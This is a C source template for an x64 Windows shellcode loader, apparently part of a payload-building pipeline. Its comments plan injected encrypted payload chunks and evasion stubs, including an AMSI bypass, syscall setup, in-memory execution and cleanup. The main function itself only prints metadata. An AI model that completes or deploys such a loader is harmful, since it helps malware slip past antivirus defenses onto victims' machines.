/*
 * Shellcode loader template - x64 CreateThread.
 *
 * Placeholder syntax: {{VARIABLE_NAME}}
 * - Module 2: inject KEY_BYTES, IVS, CHUNK_SIZES, ENCODED_CHUNKS, ESCAPE_BYTE_DECL, DECOY_COUNT_DECL
 * - Module 3: inject AMSI_BYPASS_STUB, SYSCALL_SETUP, DECODE_STUB, MEMORY_EXEC_STUB, CLEANUP_STUB
 *
 * Build:
 *   x86_64-w64-mingw32-gcc -O2 -o loader.exe loader.c -lbcrypt -lws2_32
 */

#include <windows.h>
#include <stdio.h>
#include <stdint.h>

// ═══════════════════════════════════════════════════════════════════════
// Injected by Module 2: Encrypted chunks metadata (declarations ONLY)
// ═══════════════════════════════════════════════════════════════════════

{{KEY_BYTES}}
{{IVS}}
{{CHUNK_SIZES}}
{{ENCODED_CHUNKS}}
{{ESCAPE_BYTE_DECL}}
{{DECOY_COUNT_DECL}}

// ═══════════════════════════════════════════════════════════════════════
// Injected by Module 3: Evasion stubs
// ═══════════════════════════════════════════════════════════════════════

{{AMSI_BYPASS_STUB}}
{{SYSCALL_SETUP}}
{{DECODE_STUB}}
{{MEMORY_EXEC_STUB}}
{{CLEANUP_STUB}}

// ═══════════════════════════════════════════════════════════════════════
// Main
// ═══════════════════════════════════════════════════════════════════════

int main(void) {
    unsigned int chunk_count = sizeof(g_chunk_sizes) / sizeof(g_chunk_sizes[0]);
    unsigned int total_size = 0;
    for (unsigned int i = 0; i < chunk_count; i++) {
        total_size += g_chunk_sizes[i];
    }

    printf("[+] Loader running (Phase 3A - Hello World)\n");
    printf("[+] Arch: x64\n");
    printf("[+] Chunk count: %u\n", chunk_count);
    printf("[+] Total size: %u\n", total_size);
    printf("[+] Escape byte: 0x%02X\n", g_escape_byte);
    printf("[+] Decoy count: %u\n", g_decoy_count);

    // Phase 3B+: Add decode stub here
    // Phase 3C+: Add memory exec
    // Phase 3F: Add cleanup

    printf("[+] Loader done (no evasion yet)\n");
    return 0;
}